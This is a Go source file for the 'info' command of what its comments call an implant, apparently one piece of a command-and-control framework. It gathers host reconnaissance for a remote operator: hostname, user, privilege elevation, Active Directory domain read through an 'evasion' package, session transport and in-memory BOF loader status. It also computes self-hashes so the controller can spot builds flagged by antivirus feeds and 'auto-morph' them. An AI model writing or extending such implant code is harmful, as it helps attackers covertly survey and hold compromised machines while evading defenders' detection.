package command

import (
	"context"
	"fmt"
	"os"
	"runtime"

	"internal/sync-mesh/pkg/buildtag"
	"internal/sync-mesh/pkg/evasion"
)

type InfoCommand struct{}

func NewInfoCommand() *InfoCommand {
	return &InfoCommand{}
}

func (c *InfoCommand) Name() string {
	return "info"
}

func (c *InfoCommand) Description() string {
	return "Displays system information"
}

func (c *InfoCommand) Execute(ctx context.Context, _ string) (string, error) {
	hostname, _ := os.Hostname()
	// The session's directory, for the same reason pwd reports it: after a `cd`
	// the process directory is not where this operator is.
	wd := SessionCwd(ctx)
	pid := os.Getpid()

	// Try to get username
	user := os.Getenv("USER")
	if user == "" {
		user = os.Getenv("USERNAME")
	}

	info := fmt.Sprintf("OS/Arch:   %s/%s\n", runtime.GOOS, runtime.GOARCH)
	info += fmt.Sprintf("Hostname:  %s\n", hostname)
	info += fmt.Sprintf("Username:  %s\n", user)
	// Elevated is a REAL privilege check (effective-uid 0 on unix; an elevated
	// process token on Windows), not a guess from the username string. The web
	// UI keys the red "elevated" node + lightning-bolt badge off this line, so
	// it must reflect the actual token/uid, never a heuristic.
	info += fmt.Sprintf("Elevated:  %t\n", isElevated())
	// Domain is the passively-read AD domain (see evasion.DomainName), the one
	// fact the operator console draws a domain node from. "how" is lower-case
	// and the key is load-bearing: pkg/adsight matches both exactly. An ABSENT
	// line means "could not tell" — an unreadable join config, macOS, a
	// workgroup box, a NetBIOS-only answer — and NEVER "not joined"; consumers
	// must not infer anything from its absence.
	if name, how, ok := evasion.DomainName(); ok {
		info += fmt.Sprintf("Domain:    %s (%s)\n", name, how)
	}
	info += fmt.Sprintf("PID:       %d\n", pid)
	info += fmt.Sprintf("CWD:       %s\n", wd)
	// HOW THIS IMPLANT IS TALKING: the transport it was launched with, and a
	// count of its live sessions by the route they actually take. Host facts
	// above, build facts below, this in between — because it is neither.
	//
	// Both lines are ABSENT when no node reported in (see linkfacts.go), which
	// is the same rule the Domain line follows: absent means "could not tell",
	// never a default. A node that CAN tell and has no sessions says "none".
	info += linkLines()
	// Whether the in-memory BOF object loader is compiled into THIS build
	// (linux+cgo / darwin+cgo / windows). The web UI keys the VNC-viewer and
	// other BOF actions off this line so an operator can't silently dispatch a
	// loader-only action to a CGO_ENABLED=0 peer that would just reply
	// "loader not compiled" and never act. Load-bearing key: "BOFLoader".
	info += fmt.Sprintf("BOFLoader: %t\n", bofLoaderActive())
	// Which capability profile this implant was BUILT with, and which capability
	// groups are compiled in. The web UI badges the node with the profile and
	// greys out commands a peer cannot run, so an operator does not dispatch into
	// a capStub. Both lines' keys are load-bearing: "Profile" and "Caps".
	info += fmt.Sprintf("Profile:   %s\n", buildtag.ProfileName())
	if buildtag.Caps != "" {
		info += fmt.Sprintf("Caps:      %s\n", buildtag.Caps)
	} else {
		info += "Caps:      all\n"
	}
	// Self-hashes let the controller's BlueCheck inventory map this running
	// implant to a tracked hash (so an on-burn auto-morph can target exactly the
	// peers running a burned build), and hand the operator the IOC forms
	// (MD5/SHA-1) that AV/YARA/threat-intel feeds key on alongside the SHA-256
	// VirusTotal uses. Computed in one streamed read (see hashFileAll). The
	// SelfSHA256 line's exact format is load-bearing — the controller parses it.
	// Best-effort: omitted entirely if the executable can't be resolved/read
	// (e.g. memfd on a non-Linux target) — never fatal, never a guess.
	if p, err := selfExePath(); err == nil {
		if d, _, err := hashFileAll(p); err == nil {
			info += fmt.Sprintf("SelfMD5:    %s\n", d.md5)
			info += fmt.Sprintf("SelfSHA1:   %s\n", d.sha1)
			info += fmt.Sprintf("SelfSHA256: %s\n", d.sha256)
		}
	}

	return info, nil
}
